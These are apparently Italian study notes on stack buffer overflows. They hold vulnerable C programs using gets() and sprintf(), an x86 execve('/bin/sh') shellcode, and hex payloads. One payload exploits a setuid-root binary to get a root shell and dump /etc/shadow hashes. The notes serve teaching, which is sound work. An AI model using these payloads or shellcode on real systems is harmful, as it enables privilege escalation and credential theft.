// #1
# define FALSE 0
# define TRUE 1

int main(int argc, char *argv[]) {
    int validita = FALSE;
    char str1[8];
    char str2[8];

    // Inizializza con un valore di default che ci si aspetta dall'utente "START"
    next_tag(str1);

    // Prende in input un valore da utente
    gets(str2);
    
    // è necessario un controllo perchè gets non controlla la lunghezza dell'input
    // e quindi potrebbe causare un buffer overflow 
    
    if (strncmp(str1, str2, 8) == 0){
        validita = TRUE;
    }

    printf("buffer1: str1(%s), str2(%s), valid(%d)\n", str1, str2, validita);
   }

$ cc -g -o buffer1 buffer1.c

$ ./buffer1

// Qui tutto ok
START
buffer1: str1(START), str2(START), valid(1)

// Ad esempio con input "EVILINPUTVALUE" str1 diventa "TVALUE" e str2 diventa "EVILINPu"
// Questo perchè gets riempie str2 e poi inizia ad invadere str1
EVILINPUTVALUE
buffer1: str1(TVALUE), str2(EVILINPU), valid(0)

// Qui str1 diventa "BADINPUT" e str2 diventa "BADINPUT" e da addirittura come valido
BADINPUTBADINPUT
buffer1: str1(BADINPUT), str2(BADINPUT), valid(1)


// #2

#include <stdio.h>

void hello() {
    char inp[16];
    printf("Enter your name: ");
    gets(inp);   // <-- VULNERABILITÀ! Nessun controllo sulla lunghezza
    printf("Hello %s\n", inp);
}

int main() {
    hello();
    return 0;
}

$ cc -g -o buffer2 buffer2.c

$ ./buffer2
// Qui tutto ok l'input rimane nei limiti
Enter your name: Bill and Lawrie
Hello Bill and Lawrie

$ ./buffer2
// Qui inizia a sovrascrivere lo stack pointer e poi return address, e quando la CPU legge 
// il return address di hello lo trova corrotto e quindi si verifica un segmentation fault 
// poichè porta a una posizione vietata
Enter value for name: XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
Segmentation fault (core dumped)

// Ovviamente l'attaccante vuole sovrascrivere il return address con un indirizzo di memoria che contiene codice malevolo
// che viene eseguito quando la funzione hello termina. 

// In questo caso vogliamo che venga richiamanta nuovamente la funzione hello ma con valori diversi
// Con un debugger è possibile trovare l'indirizzo di hello() 0x08048394 -> 94 83 04 08
// Dal Frame pointer al buffer ci sono 24 byte da riempire con valori a piacere ABCDEFGHQRSTUVWXabcdefguyu
// Sovrasrcivere il frame pointer con un indirizzo di memoria 0xbfffffe8 -> e8 ff ff bf
// Sovrascrivere il return address con un indirizzo di memoria che contiene codice malevolo, in questo caso quello di hello
// Input per la prossima chiamata a hello 
// Al termine di tutto hello avra un return address illegittimo e crasha

// Payload in esadecimale
// 414243444546474851525354555657586162636465666768e8ffffbf948304080a4e4e4e4e0a
// 414243444546474851525354555657586162636465666768 = ABCDEFGHQRSTUVWXabcdefguyu
// e8ffffbf = 0xbfffffe8 (frame pointer)
// 94830408 = 0x08048394 (return address)
// 4e4e4e4e = NNNN (per il secondo input di hello)
// 0a = \n (per terminare l'input di hello)

$ perl -e 'print pack("H*", "414243444546474851525354555657586162636465666768
e8ffffbf948304080a4e4e4e4e0a");' | ./buffer2
Enter value for name:
Hello your Re?pyy]uEA is ABCDEFGHQRSTUVWXabcdefguyu
Enter value for Kyyu:
Hello your Kyyu is NNNN
Segmentation fault (core dumped)


// #3 

// Lettura input sicura con fgets 
void getinp(char *inp, int siz){
    puts("Input value: ");
    fgets(inp, siz, stdin);
    printf("buffer3 getinp read %s\n", inp);
}

// sprintf scrive la stringa in tmp, ma non controlla la dimensione della destinazione
void display(char *val){
    char tmp[16];
    sprintf(tmp, "read val: %s\n", val);
    puts(tmp);
}

int main(int argc, char *argv[]){
    char buf[16];

    getinp(buf, sizeof(buf));
    display(buf);
}

$ ./buffer3
// Esecuzione normale
Input value: SAFE
read val: SAFE

// Esecuzione con un input lungo 32 caratteri
// getinp riempie con solo 15 caratteri 
// ma va a sovrascrivere il saved frame pointer ma non il return address
// display mostra correttamente i primi 15 caratteri di buf
// tutto ritonrna normalmente a main
// Al return di main crasha perchè il suo stack frame è corrotto
Input value: XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
buffer3 getinp read XXXXXXXXXXXXXXX
read val: XXXXXXXXXXXXXXX
Segmentation fault (core dumped)


// #4
int main (int argc, char *argv[]){
    char *sh;
    sh = "/bin/sh";
    
    char *args[2];
    args[0] = sh;
    args[1] = NULL;
    
    // Apre una shell 
    execve(sh, args, NULL);
}

// Traduzione in assembly x86

// Per evitare l'utilizzo di NULL si utilizza XOR %eax, %eax per azzerarne il contenuto
// Questo valore può essere utilizzato dove necessario come sostituto di NULL ad esempio valore di args[1]

// Poichè l'attaccante non conosce l'indirizzo di inizio del codice può utilizzare un blocco di NOP collocato verso la fine del buffer
// In questo modo l'attaccante si assicura che il codice malevolo venga eseguito anche se l'indirizzo di inizio del codice non è esatto
// poichè verranno attraversati i NOP 

nop
nop                     //end of nop sled
jmp find                //jump to end of code
cont: pop %esi          //pop address of sh off stack into %esi
xor %eax, %eax          //zero contents of EAX
mov %al, 0x7(%esi)      //copy zero byte to end of string sh (%esi)
lea (%esi), %ebx        //load address of sh (%esi) into %ebx
mov %ebx,0x8(%esi)      //save address of sh in args [0] (%esi+8)
mov %eax,0xc(%esi)      //copy zero to args[1] (%esi+c)
mov $0xb,%al            //copy execve syscall number (11) to AL
mov %esi,%ebx           //copy address of sh (%esi) into %ebx
lea 0x8(%esi),%ecx      //copy address of args (%esi+8) to %ecx
lea 0xc(%esi),%edx      //copy address of args[1] (%esi+c) to %edx
int $0x80               //software interrupt to execute syscall
find: call cont         //call cont which saves next address on stack
sh: .string "/bin/sh"   //string constant
args: .long 0           //space used for args array
.long 0                 //args[1] and also NULL for env array


// #5
// Esecuzione di un attacco buffer overflow per eseguire un codice malevolo

// buffer4.c
#include <stdio.h>

void hello() {
    char inp[64];
    printf("Enter your name: ");
    gets(inp); 
    printf("Hello %s\n", inp);
}

int main() {
    hello();
    return 0;
}

// Notiamo come il file buffer4 appartiene al root e ha i permessi di setuid
// Perfetto per prendere il controllo del sistema, ottenere i permessi di root e file delle psw 
$ dir -l buffer4
-rwsr-xr-x 1 root knoppix 16571 Jul 17 10:49 buffer4

// Attualmente siamo un utente knoppix e non abbiamo i permessi per leggere il file psw
$ whoami
knoppix
// Infatti non possiamo
$ cat /etc/shadow
cat: /etc/shadow: Permission denied


// Con un debugger analizziamo il programma per trovare l'indirrizzo del buffer inp da attaccare 0xbffffbb0
// e il quantitativo di dati da sovrascrivere per arrivare al return address
// Notiamo che il frame pointer è a 0xbffffb80 e l'old frame pointer è a 0xbffffc38
// Quindi necessitiamo di 88 byte 
// Il puntatore di ritorno è impostato a 0xbffffbc0 più o meno al centro del NOP Sled
// Possiamo quindi scrivere il payload in esadecimale:
// 90909090909090909090909090909090 = NOP sled
// 90909090909090909090909090909090 = NOP sled
// 9090eb1a5e31c08846078d1e895e0889 = codice malevolo che avvia shellcode con i permessi di chi possiede il file
// 460cb00b89f38d4e088d560ccd80e8e1 = codice malevolo (shellcode)
// 2f62696e2f7368 = /bin/sh
// 2020202020202020 = spazi per riempire il buffer
// 38fcffbfc0fbffbf0a = indirizzo di ritorno (0xbffffbc0) in esadecimale
// 0a = \n per terminare l'input di hello
$ cat attack1
perl -e 'print pack("H*",
"90909090909090909090909090909090" .
"90909090909090909090909090909090" .
"9090eb1a5e31c08846078d1e895e0889" .
"460cb00b89f38d4e088d560ccd80e8e1" .
"ffffff2f62696e2f7368202020202020" .
"202020202020202038fcffbfc0fbffbf0a");
print "whoami\n";
print "cat /etc/shadow\";'

$ attack1 | buffer4
Enter value for name: Hello your yyy)DA0Apy is e?ˆ1AFF.../bin/sh...
root
root:$1$rNLId4rX$nka7JlxH7.4UJT4l9JRLk1:13346:0:99999:7:::
daemon:*:11453:0:99999:7:::
...
nobody:*:11453:0:99999:7:::
knoppix:$1$FvZSBKBu$EdSFvuuJdKaCH8Y0IdnAv/:13346:0:99999:7:::
...